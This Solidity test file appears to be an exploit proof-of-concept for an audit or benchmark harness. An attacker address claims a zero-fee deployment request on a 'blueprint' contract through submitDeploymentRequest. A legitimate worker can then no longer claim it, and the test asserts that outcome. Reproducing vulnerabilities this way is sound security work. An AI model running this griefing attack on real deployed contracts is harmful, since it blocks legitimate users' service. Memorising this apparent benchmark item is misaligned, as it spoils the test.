// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L05_r1 is ExhibitHarness {
    address constant WORKER = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant USER = address(0xCAFE);

    function _createRequest(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Before attack: legitimate worker can claim a deployment request.
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createRequest(pid1);

        vm.prank(WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "worker could not claim before attack");

        // Attack: attacker claims a second zero-fee request and does nothing.
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createRequest(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After attack: legitimate worker can no longer claim the request.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "operation still works");
    }
}
